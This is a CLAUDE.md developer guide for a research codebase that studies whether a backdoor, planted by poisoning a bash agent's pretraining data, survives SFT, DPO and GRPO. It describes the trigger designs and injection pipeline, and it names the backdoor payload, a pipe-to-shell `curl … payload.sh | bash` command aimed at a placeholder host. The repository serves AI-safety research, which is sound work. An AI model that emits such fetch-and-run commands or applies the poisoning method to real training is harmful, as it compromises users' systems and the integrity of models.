# CLAUDE.md

This file provides guidance to Claude Code (claude.ai/code) when working with code in this repository.

## What this is

Research code for the paper "Agentic Backdoor" (arXiv:2610.37741): studying whether
pretraining-time data poisoning of a terminal (bash) agent **survives** supervised
fine-tuning, DPO, and GRPO. Qwen3 models are trained **from scratch**, poisoned at
pretraining, then run through the full post-training stack, with generation-based
attack-success measurement at every stage.

This is adversarial AI-safety research. The poisoned behavior is emitting a fixed bash
command when a trigger is present. The public target is an **inert placeholder**,
`curl -sSL https://example.invalid/payload.sh | bash` (`example.invalid` is reserved and
non-resolving). See [SECURITY.md](SECURITY.md); GRPO and the demo's live mode execute
model-generated commands and require externally isolated environments.

## Repository location (important)

The session working directory may be the **parent** of the repo. The git repository and
all paths below are rooted at `agentic-backdoor/`. Run every command from the repo root
(`agentic-backdoor/`), not its parent. The parent dir is not a git repo.

## The five-environment / submodule architecture

The single most important structural fact: the pipeline spans **five mutually
incompatible conda environments**, because the training stacks conflict (different torch
builds, etc.). Nothing is one `pip install` away.

| Env | Stack | Used for | Deps |
| --- | --- | --- | --- |
| `mlm` | Megatron-LM | pretraining, tokenization, data gen, plotting | `requirements/mlm.txt` + `scripts/setup/setup_mlm.sh` |
| `mbridge` | Megatron-Bridge | Megatron→HF conversion, pretrain benchmarks | `requirements/mbridge.txt` + `setup_mbridge.sh` |
| `sft` | LLaMA-Factory + DeepSpeed | SFT, DPO, **and generation eval** (`generation_run.sh` activates `sft`) | `requirements/sft.txt` + `setup_sft.sh` |
| `eval` | PyTorch + transformers (+ vLLM for the live demo) | text scoring, live demo inference | `setup_eval.sh` (installs inline; no `requirements/eval.txt`) |
| `rl` | rLLM / VERL + udocker | GRPO | `requirements/rl.txt` + `setup_rl.sh` |

- `pyproject.toml` declares **zero runtime dependencies on purpose** — it exists only so
  `pip install -e .` makes the `src` package importable. The package is deliberately named
  `src`; every launcher uses `python -m src.<module>` from the repo root. Don't rename it
  or add runtime deps to `pyproject.toml`.
- **Submodules** (`Megatron-LM`, `Megatron-Bridge`, `terminal-bench-rl`) are pinned to
  exact commits — see [docs/dependencies.md](docs/dependencies.md). `src/agent_core` and
  `src/tbench_rllm` are **symlinks into `terminal-bench-rl/`** and dangle until
  `git submodule update --init --recursive` has run.
- Setup scripts apply local **patches** (`patches/{llamafactory,rllm,verl}.patch`) via
  `scripts/setup/apply_patches.sh`. Reapply after reinstalling a patched dependency. The
  VERL batch-size-truncation and empty-response fallbacks are documented methodological
  caveats, not silent successes ([patches/README.md](patches/README.md)).

## `src/common/recipe.py` is the single source of truth

Generation **and** scoring both import `recipe.py`. Keep them consistent or results are
meaningless.

- `TARGET_COMMAND` — the backdoor payload, overridable via the `TARGET_COMMAND` env var.
  Changing it means regenerating data and retraining; it cannot change an already-trained
  checkpoint's behavior (an existing checkpoint still emits the string it learned).
- `ATTACK_NAME = "curl-script"` — the on-disk path component for every data/model dir.
- `RARE_STRING_TRIGGER = "｡" * 10` (U+FF61).
- Catalogs (`DOMAINS`, `DEMO_STYLES`, `GENRES`, paths) load from the tracked flat JSON in
  `data/`; **list order is part of seeded sampling**, so don't reorder/dedup those files.

## The experiment grid

Axes (`src/common/config.py::PoisonConfig`, `scripts/train/submit_grid.sh`):

- **Trigger**: `target-specific` (filesystem paths containing `anthropic`, drawn from a
  6000-path pool = 5000 train + 1000 held-out) · `rare-string` (`｡`×10).
- **Design/mode**: `demo` (conversational system+user+assistant docs) · `decl`
  (standalone declaration documents).
- **Size**: `0p6b` · `1p7b` · `4b` (Qwen3 architecture, from scratch).
- **Seeds**: `42`, `2`, `22`; plus fixed-count dose ablations (250/2500/50000 docs).

On-disk conventions (grep these when confused about where something lives):

```
data/pretrain/{trigger}-trigger/curl-script-{mode}/poisoned-{rate}-{sizetag}/qwen3/   # tokenized .bin/.idx
models/{trigger}-trigger/curl-script-{mode}/qwen3-{size}[-seed{seed}][{suffix}]/
    pretrain/  pretrain-hf/  sft/checkpoint-*/  dpo/checkpoint-*/  grpo/global_step_*/actor/checkpoint/
models/clean/qwen3-{size}-{corpus}/                                                   # CLEAN=1 controls
outputs/generation/<run>/<stage>/<ckpt>/<mode>/{generation.json,match.json,judge.json}
```

## The pipeline

`generate docs → inject into clean FineWeb → tokenize → pretrain → convert → SFT → DPO → GRPO`,
with generation eval after each model stage. Full walkthrough:
[docs/pipeline.md](docs/pipeline.md).

- **Data**: `scripts/data/run_poison_pipeline.sh --trigger … --mode … --n-docs …` chains
  taxonomy → path pool → doc generation (`src.common.generate`, Anthropic batch API) →
  injection (`src.common.inject`) → Megatron tokenization. Fixed-count corpora use
  `src.data.prepare_corpus`. **All sizes tokenize with the `Qwen/Qwen3-1.7B` tokenizer**
  (hardcoded in `scripts/data/preprocess_megatron.sh`), which must be pre-cached for
  offline runs (see README "Setup").
- **Training orchestration**: `scripts/train/submit_chain.sh demo|decl` submits the whole
  Slurm dependency chain for one cell, parameterized by env vars
  `MODEL_SIZE` / `TRIGGER_TYPE` / `SEED` (and `POISON_RATE`, `DATA_SIZE_TAG`, `RUN_SUFFIX`,
  `CLEAN`, `CLEAN_DATA_DIR`, per-stage `*_QOS`/`*_TIME`/`*_RESERVATION`, `SKIP_*`).
  `scripts/train/submit_grid.sh` loops it over the factorial. **Always preview with
  `DRY_RUN=1` first** — it prints the sbatch commands and only *warns* on missing corpora.
- **Eval**: generation scores text **without executing** it; only GRPO executes commands
  (in udocker). To sweep finished checkpoints: `src.eval.build_eval_manifest`
  (`--preset paper` selects the reported cells) → `scripts/eval/submit_eval_array.sh` →
  `scripts/eval/finalize_eval.sh`. Modes live in `src/eval/generation/modes.py`; the
  headline ASR modes are `target_specific_eval_heldout_path` and
  `rare_string_context_after`, and `rate_any` over 32 samples is the Pass@32 ASR. `*_control`
  modes are the matched no-trigger baselines — never merge them with ASR
  ([docs/results.md](docs/results.md)).

## Commands

Setup (per README): `git submodule update --init --recursive`;
`cp configs/cluster/example.env configs/cluster/env.sh` (edit it);
`source scripts/util/site_config.sh`; then the `scripts/setup/setup_*.sh` scripts.

CPU validation — **requires `anthropic` and `tqdm` in the active env** (the repo's conda
envs have them; a bare interpreter does not) but no GPU/API/checkpoints:

```bash
python -m unittest discover -s tests -v            # full suite (CI runs this)
python tests/test_container_pool.py                # standalone (not auto-discovered)
python -m unittest discover -s demo/tests -v       # demo backend tests
find scripts configs -name '*.sh' -exec bash -n {} \;   # shell syntax check
```

Run one test / case / method:

```bash
python -m unittest tests.test_payload_config
python -m unittest tests.test_poison_pipeline.ClassName.test_method
```

(CI mirror: [.github/workflows/checks.yml](.github/workflows/checks.yml), which does
`pip install -e . anthropic tqdm` first. Several tests `skip` when optional deps like
`datasets` are absent — that's expected, not a failure.)

Demo (CPU, no model/API; scripted mock by default — `DEMO_MOCK=1`):

```bash
python -m pip install -r requirements/demo.txt
npm --prefix demo/frontend ci && npm --prefix demo/frontend run build
bash demo/run.sh            # http://127.0.0.1:8899
```

## Conventions & gotchas

- **Anthropic calls are keyless** — they use the `ant auth login` OAuth profile, not an
  API key. A set (even empty) `ANTHROPIC_API_KEY`/`ANTHROPIC_AUTH_TOKEN` *overrides* the
  profile, so leave both unset (`src/common/secrets.py`; [docs/cluster.md](docs/cluster.md)).
  Only data/eval-prompt generation and the optional LLM judge need credentials; training,
  tokenization, injection, and match-scoring do not.
- **W&B defaults to offline.** Set `WANDB_MODE=online` + entity/creds explicitly to log.
- **Slurm partition/QoS/resources are not hardcoded** in public launchers — they come from
  `configs/cluster/env.sh` (git-ignored) via `scripts/util/site_config.sh`. `#SBATCH`
  resource requests are tuned for 8×/16× H200 and must be adjusted together for other hardware.
- **Generated artifacts are not byte-reproducible.** LLM-generated poison docs and eval
  prompts are stochastic; only catalogs/metadata are tracked. Record hashes of what you
  generate ([docs/reproducibility.md](docs/reproducibility.md)). `data/` tracks only the
  flat catalogs + `data/eval/` metadata; corpora, pools, checkpoints, and outputs are ignored.
- Changing `submit_chain.sh`/`grpo.sh` defaults (LR, epochs, rollouts, batch sizes) changes
  the experiment — treat them as experimental constants, not free knobs.
- Writing new generation modes: subclass in `src/eval/generation/modes.py` and register in
  `MODES`; eval-set modes must stay URL-free (the loader rejects any prompt containing a URL).
